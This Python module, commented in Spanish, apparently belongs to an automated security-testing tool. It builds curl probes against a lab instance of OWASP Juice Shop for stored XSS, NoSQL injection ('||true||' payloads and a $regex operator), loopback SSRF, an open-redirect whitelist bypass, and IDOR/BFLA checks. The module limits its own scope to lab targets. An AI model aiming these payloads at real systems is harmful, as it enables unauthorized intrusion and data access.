"""Encadenado autenticado de laboratorio (Fase 10).

La corrida Fase 8 contra Juice Shop (índice 74.4, cobertura 66.7 %)
no detectó XSS, NoSQL, SSRF ni open redirect. El diagnóstico no era
el detector: las sondas no llegaban a la evidencia.

- XSS: la SPA Angular no devuelve el marcador en HTML del servidor y
  ``POST /api/Feedbacks`` sin captcha se rechaza. Aquí se guarda el
  marcador inocuo por vías servidor reales: reseña de producto con
  sesión de laboratorio y feedback con el captcha que la propia API
  devuelve (``GET /rest/captcha`` incluye la respuesta), y se lee el
  listado para confirmar persistencia sin codificar.
- NoSQL: la corrida 13 probó que track-order no diferencia en el
  contenedor (control e inyección devuelven 1: Juice Shop sanea el
  id en entorno contenedor y rellena ``data[0]={orderId:id}`` si no
  hay pedidos). Fase 10.3: operador ``$regex`` anclado al ``_id`` de
  la reseña propia de laboratorio en ``PATCH /rest/products/reviews``
  frente a control inexistente (modifica solo la reseña propia,
  nunca todas), más lectura diferencial de reseñas y track-order
  contando solo pedidos reales (sin el placeholder).
- SSRF: ``/profile/image/url`` exige sesión por cookie y el campo
  en el formulario multipart del perfil (multer); con JSON o
  urlencoded el campo puede no llegar y responde 302 a /profile sin
  descargar nada (corridas 13 y 14). Fase 10.4 envía ``imageUrl``
  como multipart (``curl -F``) al loopback del propio blanco, verifica
  antes que el destino interno responde 200 y lee el archivo subido
  tras cada paso (las lecturas idénticas ya no se deduplican).
- Open redirect: la lista blanca se comprueba por subcadena, así que
  un destino marcador ``.invalid`` que lleve la URL permitida como
  parámetro/fragmento/ruta la supera. ``curl`` no sigue la
  redirección (sin ``-L`` en la lista blanca): el destino nunca se
  visita y ningún tercero real es destino.

El token vive solo en memoria del proceso: argv y salida se redactan
antes de persistir o de ir al modelo (``evidencia.redactar``).
Todo pasa por la puerta y la lista blanca del ejecutor sandbox.
Sin robo de sesión, sin exfiltración, sin DoS.
"""

from __future__ import annotations

import base64
import json
import re
from urllib.parse import urlparse

from .detectores import MARCADOR_XSS

# Cuenta de laboratorio propia (dominio .invalid: no es de nadie).
# Fija a propósito: si ya existe de una corrida anterior, el registro
# devuelve error pero el login sigue funcionando con la misma clave.
EMAIL_LAB = "optimus-lab-fase10@example.invalid"
CLAVE_LAB = "OptimusLab123!"
# URL de la lista blanca de redirect de Juice Shop: va solo como
# subcadena dentro del destino marcador .invalid, nunca como destino.
URL_LISTA_BLANCA = "https://github.com/juice-shop/juice-shop"
DESTINO_MARCADOR = "https://optimus.invalid/optimus-lab"

_RE_TOKEN = re.compile(
    r'"token"\s*:\s*"([A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.'
    r'[A-Za-z0-9_\-]+)"')


def extraer_token(salida: str) -> str | None:
    """Token JWT de la respuesta de login, o None."""
    m = _RE_TOKEN.search(salida or "")
    return m.group(1) if m else None


def extraer_id_usuario(salida: str, token: str | None = None) -> int | None:
    """Id del usuario de laboratorio (registro o payload del JWT)."""
    m = re.search(r'"id"\s*:\s*(\d+)', salida or "")
    if m:
        return int(m.group(1))
    if token:
        partes = token.split(".")
        if len(partes) == 3:
            try:
                carga = json.loads(base64.urlsafe_b64decode(
                    partes[1] + "=" * (-len(partes[1]) % 4)))
                # Fase 10.2: Juice Shop anida el id en data.id del
                # JWT. Con la cuenta ya existente el registro no
                # devuelve id y el payload plano era None: usuario_id
                # quedaba None y las lecturas SSRF nunca se lanzaban
                # (corrida 12 sin SSRF pese a XSS autenticado OK).
                if isinstance(carga, dict):
                    for candidato in (carga, carga.get("data")):
                        if isinstance(candidato, dict) and isinstance(
                                candidato.get("id"), int):
                            return candidato["id"]
            except (ValueError, json.JSONDecodeError):
                pass
    return None


def extraer_captcha(salida: str) -> tuple[int, str] | None:
    """(captchaId, respuesta) de ``GET /rest/captcha``, o None.

    La API de Juice Shop devuelve la respuesta junto al reto; usarla
    es la vía servidor real para el feedback. Si otra app no la
    devuelve, no se adivina: la sonda de feedback se omite.
    """
    id_m = re.search(r'"captchaId"\s*:\s*(\d+)', salida or "")
    ans_m = re.search(r'"answer"\s*:\s*"?(-?\d+)"?', salida or "")
    if id_m and ans_m:
        return int(id_m.group(1)), ans_m.group(1)
    return None


def _json_sin_metacaracteres(datos: dict) -> str:
    """JSON con < > como \u003c/\u003e: la lista blanca del
    ejecutor rechaza metacaracteres en el argv y el servidor JSON
    los decodifica al marcador real al guardar."""
    return json.dumps(datos).replace("<", "\\u003c").replace(
        ">", "\\u003e")


def _curl(url: str, *extra: str) -> list[str]:
    return ["curl", "-s", "-i", "--max-time", "15", *extra, url]


def _puerto_de(base: str) -> int:
    return urlparse(base).port or 80


def accion_registro(base: str) -> list[str]:
    """Registro del usuario de laboratorio (sin rol inyectado)."""
    cuerpo = json.dumps({
        "email": EMAIL_LAB, "password": CLAVE_LAB,
        "passwordRepeat": CLAVE_LAB,
        "securityQuestion": {"id": 1},
        "securityAnswer": "optimus-lab"})
    return _curl(f"{base}/api/Users", "-X", "POST",
                 "-H", "Content-Type: application/json", "-d", cuerpo)


def accion_login(base: str, intento: int = 0) -> list[str]:
    cuerpo = json.dumps({"email": EMAIL_LAB, "password": CLAVE_LAB})
    extra = (["-H", f"X-Optimus-Intento: {intento}"]
             if intento else [])
    return _curl(f"{base}/rest/user/login", "-X", "POST",
                 "-H", "Content-Type: application/json", *extra,
                 "-d", cuerpo)


def accion_whoami(base: str, token: str,
                  intento: int = 0) -> list[str]:
    """Identidad de la sesión de laboratorio (respaldo del id)."""
    sufijo = f"?optimus_intento={intento}" if intento else ""
    return _curl(f"{base}/rest/user/whoami{sufijo}",
                 "-H", f"Authorization: Bearer {token}",
                 "-H", f"Cookie: token={token}")


def accion_captcha(base: str, intento: int = 0) -> list[str]:
    sufijo = f"?optimus_intento={intento}" if intento else ""
    return _curl(f"{base}/rest/captcha{sufijo}")


def acciones_sin_sesion(base: str) -> list[list[str]]:
    """NoSQL (track-order diferencial), open redirect y DOM XSS.

    El destino del redirect es el marcador ``.invalid``; la URL de la
    lista blanca viaja solo como subcadena (parámetro, fragmento o
    ruta) para superar la comprobación por subcadena. ``curl`` no
    sigue redirecciones: la petición va solo al objetivo del contrato.
    """
    return [
        # NoSQL: control inexistente e inyecciones booleanas de
        # lectura (con y sin espacios: el $where de marsdb es
        # sensible al formato según versión).
        _curl(f"{base}/rest/track-order/optimus-inexistente-7f3a"),
        _curl(f"{base}/rest/track-order/"
              "%27%20%7C%7C%20true%20%7C%7C%20%27"),
        _curl(f"{base}/rest/track-order/%27%7C%7Ctrue%7C%7C%27"),
        # Fase 10.3: lectura diferencial de reseñas ($where
        # this.product == id). Control producto inexistente frente
        # a inyección booleana; en contenedor el id se sanea a
        # número y no diferencia: lo dice el diagnóstico, y la
        # prueba que sí diferencia es el operador sobre la reseña
        # propia (acciones_nosql_operador).
        _curl(f"{base}/rest/products/999999/reviews"),
        _curl(f"{base}/rest/products/999999%7C%7Ctrue/reviews"),
        # Open redirect: bypass de lista blanca hacia .invalid.
        _curl(f"{base}/redirect?to={DESTINO_MARCADOR}"
              f"?pwned={URL_LISTA_BLANCA}"),
        _curl(f"{base}/redirect?to={DESTINO_MARCADOR}"
              f"%23{URL_LISTA_BLANCA}"),
        _curl(f"{base}/redirect?to=https://optimus.invalid/"
              f"{URL_LISTA_BLANCA}"),
        # DOM XSS: JS servido por el blanco (sumideros HTML). Si el
        # bundle lleva hash y /main.js no existe, queda como límite
        # documentado: el XSS DOM puro exige navegador.
        _curl(f"{base}/main.js"),
    ]


def accion_crear_resena_lab(base: str, token: str, producto: int = 1,
                            marcador_unico: str | None = None
                            ) -> list[str]:
    """Reseña propia con marcador único de la corrida (Fase 10.4)."""
    auth = ["-H", f"Authorization: Bearer {token}",
            "-H", f"Cookie: token={token}"]
    mensaje = f"{MARCADOR_XSS} optimus-lab"
    if marcador_unico:
        mensaje += f" {marcador_unico}"
    return _curl(f"{base}/rest/products/{producto}/reviews",
                 "-X", "PUT", "-H", "Content-Type: application/json",
                 *auth, "-d", _json_sin_metacaracteres({
                     "message": mensaje, "author": EMAIL_LAB}))


def accion_listar_resenas_lab(base: str, token: str,
                              producto: int = 1,
                              intento: int = 0) -> list[str]:
    """Listado de reseñas; el intento varía el argv para reintentar.

    Sin variar, la deduplicación global de argv de la corrida
    descartaba los reintentos y las lecturas repetidas con estado
    (causa SSRF/NoSQL de la corrida 14).
    """
    auth = ["-H", f"Authorization: Bearer {token}",
            "-H", f"Cookie: token={token}"]
    sufijo = f"?optimus_intento={intento}" if intento else ""
    return _curl(f"{base}/rest/products/{producto}/reviews{sufijo}",
                 *auth)


def acciones_autenticadas(base: str, token: str,
                          usuario_id: int | None = None,
                          captcha: tuple[int, str] | None = None,
                          marcador_unico: str | None = None,
                          producto_resena: int = 1
                          ) -> list[list[str]]:
    """XSS almacenado (reseña + feedback) y SSRF autenticado.

    Orden importante: primero se guarda el marcador y se lee el
    listado; en SSRF se verifica el destino interno, se descarga el
    robots/versión del loopback, se lee el archivo subido con su
    contenido y solo después va el control inexistente (que no debe
    producir ese contenido). En realidad el control va primero para
    el diferencial antes/después de la imagen guardada.
    """
    auth = ["-H", f"Authorization: Bearer {token}",
            "-H", f"Cookie: token={token}"]
    puerto = _puerto_de(base)
    acciones = [
        accion_crear_resena_lab(base, token, producto_resena,
                                marcador_unico),
        accion_listar_resenas_lab(base, token, producto_resena),
    ]
    if captcha is not None:
        captcha_id, respuesta = captcha
        cuerpo = {"comment": f"{MARCADOR_XSS} optimus-lab",
                  "rating": 1, "captchaId": captcha_id,
                  "captcha": respuesta}
        if usuario_id is not None:
            cuerpo["UserId"] = usuario_id
        acciones += [
            _curl(f"{base}/api/Feedbacks", "-X", "POST",
                  "-H", "Content-Type: application/json", *auth,
                  "-d", _json_sin_metacaracteres(cuerpo)),
            _curl(f"{base}/api/Feedbacks", *auth),
        ]
    # Fase 10.4: destino interno verificable desde fuera (misma app):
    # si /rest/admin/application-version o /robots.txt no responden
    # 200 en el objetivo, el diagnóstico lo dice en ese paso y no se
    # culpa a la descarga. Solo rutas del propio objetivo.
    acciones += [
        _curl(f"{base}/rest/admin/application-version", *auth),
        _curl(f"{base}/robots.txt", *auth),
    ]
    # SSRF autenticado: solo loopback del propio blanco, mismo
    # puerto. Orden diferencial: control inexistente primero (en una
    # SPA guarda el index.html, sin marcador interno), se lee la
    # imagen; después la descarga interna y se lee otra vez.
    def _image_url(url_interna: str) -> list[str]:
        # Fase 10.4: multipart, como el formulario real del perfil
        # (multer). Con JSON (corrida 13) o urlencoded (corrida 14)
        # imageUrl no llegaba: 302 a /profile sin descargar. La
        # sesión va por cookie token=, que es lo que lee la ruta
        # (authenticatedUsers.get(req.cookies.token)).
        return _curl(f"{base}/profile/image/url", "-X", "POST",
                     *auth, "-F", f"imageUrl={url_interna}")

    def _leer_subida(intento: int = 0) -> list[str] | None:
        # Fase 10.4: cada lectura lleva intento distinto; sin eso la
        # deduplicación global descartaba la segunda/tercera lectura
        # (mismo argv, estado distinto tras cada descarga).
        if usuario_id is None:
            return None
        sufijo = f"?optimus_intento={intento}" if intento else ""
        return _curl(
            f"{base}/assets/public/images/uploads/"
            f"{usuario_id}.jpg{sufijo}", *auth)

    acciones.append(_image_url(
        f"http://localhost:{puerto}/optimus-inexistente-7f3a.txt"))
    if (lectura := _leer_subida(1)) is not None:
        acciones.append(lectura)
    acciones.append(_image_url(
        f"http://localhost:{puerto}/rest/admin/application-version"))
    if (lectura := _leer_subida(2)) is not None:
        acciones.append(lectura)
    acciones.append(_image_url(
        f"http://localhost:{puerto}/robots.txt"))
    if (lectura := _leer_subida(3)) is not None:
        acciones.append(lectura)
    return acciones


def extraer_id_resena_lab(salida: str,
                          marcador_unico: str | None = None
                          ) -> str | None:
    """_id de la reseña propia de laboratorio en el listado, o None.

    Fase 10.4: prioridad al marcador único de la corrida; si no,
    autor de laboratorio/marcador XSS eligiendo la más reciente (la
    última del listado, no la de una corrida anterior). En JSON
    truncado se busca el ``_id`` en una ventana a ambos lados del
    marcador/autor: el orden de campos de MarsDB puede poner el
    ``_id`` antes o después del mensaje y la salida se corta a
    8 000 caracteres por la cabeza. Nunca se usa un _id ajeno: sin
    marcador ni autor propio en la ventana, no se devuelve nada.
    """
    texto = salida or ""
    cuerpo = texto.split("\n\n", 1)[-1]
    try:
        datos = json.loads(cuerpo)
    except (json.JSONDecodeError, TypeError):
        datos = None
    if isinstance(datos, dict) and isinstance(datos.get("data"), list):
        resenas = [r for r in datos["data"] if isinstance(r, dict)
                   and r.get("_id")]
        if marcador_unico:
            for resena in reversed(resenas):
                if marcador_unico in str(resena.get("message", "")):
                    return str(resena["_id"])
        for resena in reversed(resenas):
            if resena.get("author") == EMAIL_LAB or \
                    "optimus-xss-7f3a" in str(
                        resena.get("message", "")):
                return str(resena["_id"])
        return None
    anclas = [a for a in (marcador_unico, EMAIL_LAB,
                          "optimus-xss-7f3a") if a]
    for ancla in anclas:
        posiciones = [m.start() for m in re.finditer(
            re.escape(ancla), texto)]
        # La más reciente primero: última aparición del ancla.
        for pos in reversed(posiciones):
            ventana_ini = max(0, pos - 700)
            ventana = texto[ventana_ini:pos + 700]
            candidatos = [(abs(ventana_ini + m.start() - pos),
                           m.group(1)) for m in re.finditer(
                r'"_id"\s*:\s*"([^"]+)"', ventana)]
            if candidatos:
                return min(candidatos)[1]
    return None


def acciones_nosql_operador(base: str, token: str,
                            resena_id: str) -> list[list[str]]:
    """Fase 10.3: operador NoSQL acotado a la reseña propia.

    Control: PATCH con id escalar inexistente (0 modificados).
    Operador: PATCH con id {"$regex": "^<id propio>$"} — si el
    servidor evalúa el operador en el filtro de documentos modifica
    exactamente la reseña propia (1); si lo tratara como literal o
    lo rechazara por tipo, modificaría 0. Nunca $ne sin anclar: eso
    tocaría todas las reseñas y no se hace.
    """
    auth = ["-H", f"Authorization: Bearer {token}",
            "-H", f"Cookie: token={token}"]
    patron = "^" + re.escape(resena_id) + "$"
    return [
        _curl(f"{base}/rest/products/reviews", "-X", "PATCH",
              "-H", "Content-Type: application/json", *auth,
              "-d", json.dumps({
                  "id": "optimus-inexistente-7f3a",
                  "message": "optimus-lab control nosql"})),
        _curl(f"{base}/rest/products/reviews", "-X", "PATCH",
              "-H", "Content-Type: application/json", *auth,
              "-d", json.dumps({
                  "id": {"$regex": patron},
                  "message": "optimus-lab nosql"})),
    ]


def acciones_autorizacion(base: str, token: str,
                          usuario_id) -> list[list[str]]:
    """Fase W17: BOLA/IDOR y BFLA diferenciales con sesión de laboratorio.

    Vertical API/GraphQL (idea de pentest-swarm, código propio). Todo
    con la sesión de laboratorio propia, acotado al objetivo del
    contrato, por la misma puerta y lista blanca; cada sonda lleva la
    cabecera ``X-Optimus-Probe`` para que el detector diferencial la
    reconozca. No se tocan datos: solo se LEE (GET) y se comparan
    estados/tamaños contra un control inexistente.

    - BOLA/IDOR (CWE-639): con el token propio se pide la cesta de
      OTRO id (``usuario_id`` +/- 1) y, como control, la de un id
      inexistente alto. Si el objeto ajeno responde 2xx con datos y el
      control no, la autorización por objeto falta.
    - BFLA (CWE-285): con el MISMO token de usuario normal se invoca
      una función de administración (listado completo de usuarios,
      configuración de administración). Si responde 2xx con datos, la
      autorización por función falta para ese rol.
    """
    auth = ["-H", f"Authorization: Bearer {token}",
            "-H", f"Cookie: token={token}"]
    acciones: list[list[str]] = []
    try:
        propio = int(usuario_id)
    except (TypeError, ValueError):
        propio = None
    if propio is not None:
        ajeno = propio + 1 if propio <= 1 else propio - 1
        acciones += [
            _curl(f"{base}/rest/basket/{ajeno}",
                  "-H", "X-Optimus-Probe: bola-ajeno", *auth),
            _curl(f"{base}/rest/basket/9000001",
                  "-H", "X-Optimus-Probe: bola-control", *auth),
        ]
    acciones += [
        _curl(f"{base}/api/Users",
              "-H", "X-Optimus-Probe: bfla-funcion", *auth),
        _curl(f"{base}/rest/admin/application-configuration",
              "-H", "X-Optimus-Probe: bfla-funcion", *auth),
    ]
    return acciones
